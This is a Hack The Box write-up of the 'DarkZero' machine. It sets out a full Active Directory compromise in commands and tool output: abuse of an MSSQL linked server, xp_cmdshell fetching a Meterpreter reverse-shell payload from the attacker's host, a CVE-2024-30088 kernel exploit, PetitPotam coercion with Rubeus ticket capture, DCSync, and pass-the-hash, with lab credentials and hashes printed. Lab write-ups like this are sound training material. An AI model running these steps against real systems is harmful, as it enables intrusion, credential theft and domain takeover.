---
title: "DarkZero"
date: 2025-11-21
tags: [windows, active-directory, mssql, kerberos, CVE-2024-30088, unconstrained-delegation, dcsync, rubeus, privesc]
difficulty: hard
platform: HTB
description: "Active Directory box featuring MSSQL lateral movement across two domains, kernel exploitation (CVE-2024-30088) via Metasploit, and a captured DC01 ticket via Rubeus + PetitPotam to DCSync the second domain."
summary: "MSSQL links cross two domains, then a captured DC01 ticket allows a DCSync"
featured: true
scene: void
chain: ["MSSQL", "Cross-domain link", "CVE-2024-30088", "DC01 TGT", "DCSync"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | DarkZero |
| **OS** | Windows |
| **Difficulty** | Hard |
| **Status** | Retired |

## TL;DR

- Hack The Box gives a starting account, `john.w`. It logs in to the MSSQL server on DC01
- That server has a link to a second one, DC02, in another domain. Through the link I am no longer a guest but an administrator of the database
- I turn on `xp_cmdshell`, get a shell as `svc_sql` and use CVE-2024-30088 to become SYSTEM on DC02
- From there I make DC01 log in to DC02, catch its Kerberos ticket and use it to ask DC01 for the Administrator hash

## Tools Used

nmapfullscan, CrackMapExec, bloodhound-python, BloodHound, impacket-mssqlclient, msfvenom, Metasploit, winPEAS, Rubeus, PetitPotam, impacket-secretsdump, evil-winrm

## Setup

The box starts with a username and password, as if I already have a normal employee account: `john.w` with `RFulUtONCOL!`.

I worked on it over several days and the machine came back with a new address each time. That is why the addresses in the output below are not all the same.

---

## Recon

I started with a scan of all TCP ports and the most common UDP ports.

```
Nmap scan report for 10.129.13.116
Host is up (0.013s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-10-05 19:21:19Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: darkzero.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.darkzero.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC01.darkzero.htb
| Not valid before: 2025-07-29T11:40:00
|_Not valid after:  2026-07-29T11:40:00
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: darkzero.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.darkzero.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC01.darkzero.htb
| Not valid before: 2025-07-29T11:40:00
|_Not valid after:  2026-07-29T11:40:00
|_ssl-date: TLS randomness does not represent time
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2022 16.00.1000.00; RC0+
|_ms-sql-ntlm-info: ERROR: Script execution failed (use -d to debug)
|_ssl-date: 2025-10-05T19:22:55+00:00; +7h00m00s from scanner time.
|_ms-sql-info: ERROR: Script execution failed (use -d to debug)
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2025-10-05T18:33:52
|_Not valid after:  2055-10-05T18:33:52
2179/tcp  open  vmrdp?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: darkzero.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.darkzero.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC01.darkzero.htb
| Not valid before: 2025-07-29T11:40:00
|_Not valid after:  2026-07-29T11:40:00
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: darkzero.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.darkzero.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC01.darkzero.htb
| Not valid before: 2025-07-29T11:40:00
|_Not valid after:  2026-07-29T11:40:00
|_ssl-date: TLS randomness does not represent time
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49891/tcp open  msrpc         Microsoft Windows RPC
49921/tcp open  msrpc         Microsoft Windows RPC
49970/tcp open  msrpc         Microsoft Windows RPC
61936/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
|_clock-skew: mean: 6h59m59s, deviation: 0s, median: 6h59m59s
| smb2-time:
|   date: 2025-10-05T19:22:18
|_  start_date: N/A
```

UDP added nothing new, only DNS, Kerberos and NTP answered.

This is a domain controller, `DC01`, for the domain `darkzero.htb`. One port does not belong to the standard set: 1433, Microsoft SQL Server. A database on a domain controller is worth a look, because every mistake in it is a mistake on the most important machine of the network.

The scan also shows a clock skew of seven hours. That comes back later.

---

## Enumeration

### The shares give nothing

I had a password, so I first checked which shares it opens.

```bash
crackmapexec smb 10.129.110.78 -u john.w -p 'RFulUtONCOL!' --shares
```

```
SMB  10.129.110.78  445  DC01  [*] Windows 10.0 Build 26100 x64 (name:DC01) (domain:darkzero.htb) (signing:True) (SMBv1:False)
SMB  10.129.110.78  445  DC01  [+] darkzero.htb\john.w:RFulUtONCOL!
SMB  10.129.110.78  445  DC01  [*] Enumerated shares
SMB  10.129.110.78  445  DC01  Share           Permissions     Remark
SMB  10.129.110.78  445  DC01  -----           -----------     ------
SMB  10.129.110.78  445  DC01  ADMIN$                          Remote Admin
SMB  10.129.110.78  445  DC01  C$                              Default share
SMB  10.129.110.78  445  DC01  IPC$            READ            Remote IPC
SMB  10.129.110.78  445  DC01  NETLOGON        READ            Logon server share
SMB  10.129.110.78  445  DC01  SYSVOL          READ            Logon server share
```

![crackmapexec SMB: no interesting shares](/images/writeups/darkzero/1.png)

The password works, but these are only the shares every domain controller has.

### BloodHound shows a second domain

Next I collected the Active Directory data, to see how accounts and machines are connected.

```bash
bloodhound-python -u 'john.w' -p 'RFulUtONCOL!' -d darkzero.htb -ns 10.129.110.78 -c All
```

```
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: darkzero.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc01.darkzero.htb
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.darkzero.htb
WARNING: LDAP Authentication is refused because LDAP signing is enabled. Trying to connect over LDAPS instead...
INFO: Found 5 users
INFO: Found 56 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 1 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.darkzero.htb
INFO: Done in 00M 25S
```

![bloodhound-python collecting data](/images/writeups/darkzero/2.png)

![JSON files output](/images/writeups/darkzero/3.png)

There is the clock again. Kerberos refuses a login when the two clocks differ by more than five minutes. The tool fell back to NTLM and finished anyway, but I would need Kerberos later, so I set my clock to the time of the target.

```bash
sudo ntpdate 10.129.110.78
```

I started neo4j, opened BloodHound and imported the JSON files.

![neo4j started](/images/writeups/darkzero/4.png)

![BloodHound login screen](/images/writeups/darkzero/5.png)

![BloodHound import](/images/writeups/darkzero/6.png)

I had hoped for a clear attack path in BloodHound and did not find one. It did give me one clue: a trust with a second domain, `darkzero.ext`.

![BloodHound graph with DARKZERO.HTB and DARKZERO.EXT, connected by a TrustedBy edge in both directions](/images/writeups/darkzero/7.png)

### A database that links to another server

That left the database I had not touched yet. Impacket has a client for it.

```bash
impacket-mssqlclient 'darkzero.htb/john.w:RFulUtONCOL!@10.129.110.78' -windows-auth
```

```
[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01): Line 1: Changed database context to 'master'.
[*] INFO(DC01): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server (160 3232)
[!] Press help for extra shell commands
SQL (darkzero\john.w  guest@master)>
```

![MSSQL login as john.w](/images/writeups/darkzero/8.png)

I was in, but only as `guest`. I did not know MSSQL well, so I tried `SELECT` queries until one of them returned something useful.

```sql
SELECT name FROM sys.servers
```

```
name
-----------------
DC01

DC02.darkzero.ext
```

![sys.servers shows DC02.darkzero.ext](/images/writeups/darkzero/9.png)

This is the second domain from BloodHound. DC01 has a **linked server**: a saved connection that lets one SQL Server run queries on another. The `help` command of mssqlclient showed that it has a command for this, `use_link`.

![The help command of mssqlclient, with use_link in the list](/images/writeups/darkzero/10.png)

```
SQL (darkzero\john.w  guest@master)> use_link "DC02.darkzero.ext"
SQL >"DC02.darkzero.ext" (dc01_sql_svc  dbo@master)>
```

![Linked to DC02](/images/writeups/darkzero/11.png)

### Why the link gives me more rights

The prompt tells the whole story. On DC01 I was `john.w` and a `guest`. On DC02 I am `dc01_sql_svc` and `dbo`, the owner of the database.

A linked server can be set up with a login mapping: whoever comes in on this side gets that account on the other side. Here a powerful account is mapped for a user as small as `john.w`. I never had to know its password, because DC01 fills it in for me.

---

## Foothold: a shell through the database

### Turn on xp_cmdshell

SQL Server has a procedure called `xp_cmdshell` that runs a Windows command. That is enough for a shell. I made a payload and shared the folder over HTTP, so DC02 could download it.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=tun0 LPORT=4444 -f exe -o meterp_x64_tcp.exe
python3 -m http.server 8000
```

My first try was blocked:

```
SQL >"DC02.darkzero.ext" (dc01_sql_svc  dbo@master)> xp_cmdshell curl 10.10.14.186:8000/meterp_x64_tcp.exe -o C:\Windows\Temp\meterp_x64_tcp.exe
[-] ERROR(DC02): Line 1: SQL Server blocked access to procedure 'sys.xp_cmdshell' of component 'xp_cmdshell' because this component is turned off as part of the security configuration for this server. A system administrator can enable the use of 'xp_cmdshell' by using sp_configure. For more information about enabling 'xp_cmdshell', search for 'xp_cmdshell' in SQL Server Books Online.
```

![xp_cmdshell blocked](/images/writeups/darkzero/12.png)

The message says how to solve it. `xp_cmdshell` is off by default, and an administrator can turn it on. Through the link I had those rights.

```sql
sp_configure 'show advanced options', 1;
RECONFIGURE;
sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

Now the same command worked. My own address had changed in the meantime.

```
SQL >"DC02.darkzero.ext" (dc01_sql_svc  dbo@master)> xp_cmdshell curl 10.10.14.138:8000/meterp_x64_tcp.exe -o C:\Windows\Temp\meterp_x64_tcp.exe
output
--------------------------------------------------------------------------------
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  7168  100  7168    0     0   227k      0 --:--:-- --:--:-- --:--:--  233k
NULL
```

![File transferred successfully](/images/writeups/darkzero/13.png)

### Catch the shell

I started a listener in Metasploit:

```
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST tun0
set LPORT 4444
run
```

![msfconsole listener ready](/images/writeups/darkzero/14.png)

And ran the file from the database:

```sql
EXEC xp_cmdshell 'C:\Windows\Temp\meterp_x64_tcp.exe';
```

```
[*] Started reverse TCP handler on 10.10.14.138:4444
[*] Sending stage (203846 bytes) to 10.129.110.78
[*] Meterpreter session 1 opened (10.10.14.138:4444 -> 10.129.110.78:56576) at 2025-10-10 00:47:05 +0000
```

![Meterpreter session opened as svc_sql](/images/writeups/darkzero/15.png)

`getuid` answered `darkzero-ext\svc_sql`. The connection comes from the address of DC01, but I am on DC02. That machine sits on an internal network, and DC01 passes its traffic on.

---

## Privilege Escalation: CVE-2024-30088

### A service account with almost nothing

`user.txt` was not on the desktop of `svc_sql`, so I needed more rights.

```
C:\Windows\system32>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeCreateGlobalPrivilege       Create global objects          Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

![whoami /priv: limited privileges](/images/writeups/darkzero/16.png)

Nothing here helps me. I wanted winPEAS to search for me. My first attempt went wrong: I asked my web server for `winPEAS.exe`, a file that was not there. The upload function of Meterpreter did work.

```
(Meterpreter 2)(C:\Users\svc_sql\AppData\local\temp) > upload /home/certifa/Desktop/htb/htb-boxes/DarkZero/winPEASx64.exe
```

![winPEAS uploaded](/images/writeups/darkzero/17.png)

```
10/09/2025  05:43 PM             7,168 meterp_x64_tcp.exe
10/09/2025  06:18 PM               335 winPEAS.exe
10/09/2025  06:28 PM        10,166,784 winPEASx64.exe
```

![Confirming winPEAS is in temp folder](/images/writeups/darkzero/18.png)

The file of 335 bytes is what is left of the first attempt: the "404" page of my own web server, saved as a program.

![winPEAS running](/images/writeups/darkzero/19.png)

![winPEAS legend](/images/writeups/darkzero/20.png)

### The right bug through the wrong clue

winPEAS prints a lot. After a long time of reading, this caught my eye:

```
RegPath: HKLM\System\CurrentControlSet\Control\Session Manager\KnownDlls
Key: *kernel32
Folder: None (PATH Injection)
File: kernel32.dll
```

![kernel32 flagged by winPEAS](/images/writeups/darkzero/21.png)

I searched for `kernel32` and ended up at a page about **CVE-2024-30088**, a bug in the Windows kernel that gives a normal user SYSTEM. It worked, but looking back, the two have nothing to do with each other. This line is about where Windows loads a library from. It says nothing about a missing kernel patch.

The real clue was the version of Windows. Microsoft fixed this bug in June 2024, for Server 2022 in build 20348.2527. Metasploit reads the version before it starts, and DC02 is on revision 2113. That is older, so the fix is missing.

### Why this works

The kernel copies security attributes of a process to memory that the process itself controls. It checks a value first and uses it a moment later. If I change that value exactly in between, the kernel writes to a place that I choose. This type of bug is called time-of-check to time-of-use. The exploit uses it to take over the rights of a SYSTEM process.

### Run the exploit

I put my session in the background and gave it to the module.

```
background
use exploit/windows/local/cve_2024_30088_authz_basep
set LHOST tun0
set LPORT 4444
set session 1
run
```

```
[*] Started reverse TCP handler on 10.10.14.138:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable. Version detected: Windows Server 2022. Revision number detected: 2113
[*] Reflectively injecting the DLL into 2496...
[+] The exploit was successful, reading SYSTEM token from memory...
[+] Successfully stole winlogon handle: 784
[+] Successfully retrieved winlogon pid: 608
[*] Sending stage (203846 bytes) to 10.129.110.78
[*] Meterpreter session 2 opened (10.10.14.138:4444 -> 10.129.110.78:56573) at 2025-10-10 01:54:03 +0000
```

![CVE-2024-30088 exploit running](/images/writeups/darkzero/22.png)

The exploit depends on timing, so it can fail. Opening a new session and running it again is all that takes.

`whoami` now says `nt authority\system`, and `user.txt` is on the desktop of Administrator.

![user.txt found on Administrator Desktop](/images/writeups/darkzero/23.png)

---

## From DC02 to DC01

### Why DC01 will hand over its ticket

I owned DC02, but `root.txt` is on DC01, in the other domain. For that I used a Kerberos setting called **unconstrained delegation**. When someone logs in to a machine with this setting, a copy of their ticket granting ticket (TGT) travels along, and the machine keeps it in memory. A TGT is proof of who you are: whoever has it can act as that account.

Domain controllers have this setting by default, and DC02 is one. As SYSTEM I can read its memory. So I only need DC01 to log in to DC02.

Between two separate forests this should not work. Since July 2019 Windows no longer sends the TGT across such a trust by default. The ticket did arrive here, so on this trust it must have been turned on again.

### Wait for a ticket with Rubeus

I uploaded Rubeus and let it look for new tickets every five seconds.

```
Rubeus.exe monitor /interval:5 /nowrap
```

```
[*] Action: TGT Monitoring
[*] Monitoring every 5 seconds for new TGTs

[*] 10/15/2025 10:32:43 PM UTC - Found new TGT:

  User                  :  DC02$@DARKZERO.EXT
  StartTime             :  10/15/2025 3:05:15 PM
  EndTime               :  10/16/2025 1:04:14 AM
  RenewTill             :  10/22/2025 3:04:14 PM
  Flags                 :  name_canonicalize, pre_authent, renewable, forwarded, forwardable
  Base64EncodedTicket   :

    [...]

[*] 10/15/2025 10:32:43 PM UTC - Found new TGT:

  User                  :  svc_sql@DARKZERO.EXT
  [...]
```

![Rubeus monitoring for TGTs](/images/writeups/darkzero/24.png)

Tickets from DC02 itself and from `svc_sql`, but not from DC01. It had no reason to log in here, so I had to give it one.

### Force DC01 to log in with PetitPotam

PetitPotam uses a Windows function for encrypted files. Any domain user can ask a server to open a file on another machine, and the server then logs in there with its own computer account. The first name is where DC01 has to go, the second is DC01 itself.

```bash
python3 /opt/tools/PetitPotam.py -d darkzero.htb -u 'john.w' -p 'RFulUtONCOL!' DC02.darkzero.ext DC01.darkzero.htb -pipe all
```

I also tried `xp_dirtree` from the database, which does something similar. PetitPotam was more reliable for me.

A moment later Rubeus showed the ticket I was waiting for:

```
[*] 10/15/2025 10:47:20 PM UTC - Found new TGT:

  User                  :  DC01$@DARKZERO.HTB
  StartTime             :  10/15/2025 3:04:27 PM
  EndTime               :  10/16/2025 1:03:41 AM
  RenewTill             :  10/22/2025 3:03:41 PM
  Flags                 :  name_canonicalize, pre_authent, renewable, forwarded, forwardable
  Base64EncodedTicket   :

    [...]
```

![DC01 TGT captured](/images/writeups/darkzero/25.png)

### Ask DC01 for the Administrator hash

Rubeus gives the ticket as base64 and Impacket wants another format. I saved it as `ticket.b64` and converted it.

```bash
base64 -d ticket.b64 > dc01.kirbi
ticketConverter.py dc01.kirbi dc01.ccache
export KRB5CCNAME=dc01.ccache
```

The ticket belongs to `DC01$`, the computer account of a domain controller. Domain controllers copy password data from each other all the time, so this account is allowed to ask for it. Doing that yourself is called **DCSync**.

```bash
secretsdump.py -k -no-pass -dc-ip 10.129.151.44 -just-dc-user Administrator @darkzero.htb
```

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:5917507bdf2ef2c2b0a869a1cba40726:::
[*] Kerberos keys grabbed
[...]
[*] Cleaning up...
```

![Administrator NTLM hash extracted](/images/writeups/darkzero/28.png)

### The detour I did not need

When I did this box, I took an extra step here. I first dumped the keys of `DC01$`, made a new ticket with them using `ticketer.py` and called that a Golden Ticket. It is not one. A Golden Ticket is signed with the key of `krbtgt`, and I used the key of a computer account.

![secretsdump with the keys of DC01$](/images/writeups/darkzero/26.png)

![ticketer.py saving a ticket for DC01$](/images/writeups/darkzero/27.png)

It was not needed either. That first dump was already a DCSync with the ticket I had caught. I could have asked for Administrator right away.

### Log in as Administrator

Windows accepts the hash in place of the password, so I did not have to crack it.

```bash
evil-winrm -i 10.129.90.31 -u Administrator -H 5917507bdf2ef2c2b0a869a1cba40726
```

```
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
darkzero\administrator
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> ls Desktop

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       10/15/2025   3:03 PM             34 root.txt
-ar---       10/15/2025   3:03 PM             34 user.txt
```

![root.txt captured as Administrator](/images/writeups/darkzero/root.png)

---

## Lessons Learned

I learned to look at who I am after every step. On DC01 I was a guest, and one command later I was an administrator on another server. The prompt showed it before I had tried anything.

I also learned to check the patch level first. I found the right kernel bug by luck, through a line in winPEAS that had nothing to do with it. The build number would have told me directly.

And I now know what a Golden Ticket is, because I made something that was not one.

If this were a real network, I would advise the owner to:

- Map linked servers to an account with only the rights the queries need, and remove links nobody uses
- Install the Windows updates of June 2024 or later on DC02
- Keep TGT delegation turned off on the trust between the two domains
- Move SQL Server off the domain controllers, so a mistake in a database stays in the database

## References

- [Rapid7: the Metasploit module for CVE-2024-30088](https://www.rapid7.com/db/modules/exploit/windows/local/cve_2024_30088_authz_basep/)
- [AttackerKB: CVE-2024-30088](https://attackerkb.com/topics/y8MOqV0WPr/cve-2024-30088)
- [Microsoft: login mappings for linked servers](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/sp-addlinkedsrvlogin-transact-sql)
- [Microsoft: xp_cmdshell](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql)
- [Microsoft: default delegation flags of a domain controller](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/useraccountcontrol-manipulate-account-properties)
- [Microsoft: TGT delegation across trusts](https://support.microsoft.com/en-us/servicing/os/windows-server/2019/08/updates-to-tgt-delegation-across-incoming-trusts-in-windows-server)
- [The Hacker Recipes: unconstrained delegation](https://www.thehacker.recipes/ad/movement/kerberos/delegations/unconstrained)
- [Rubeus](https://github.com/GhostPack/Rubeus) and [PetitPotam](https://github.com/topotam/PetitPotam)
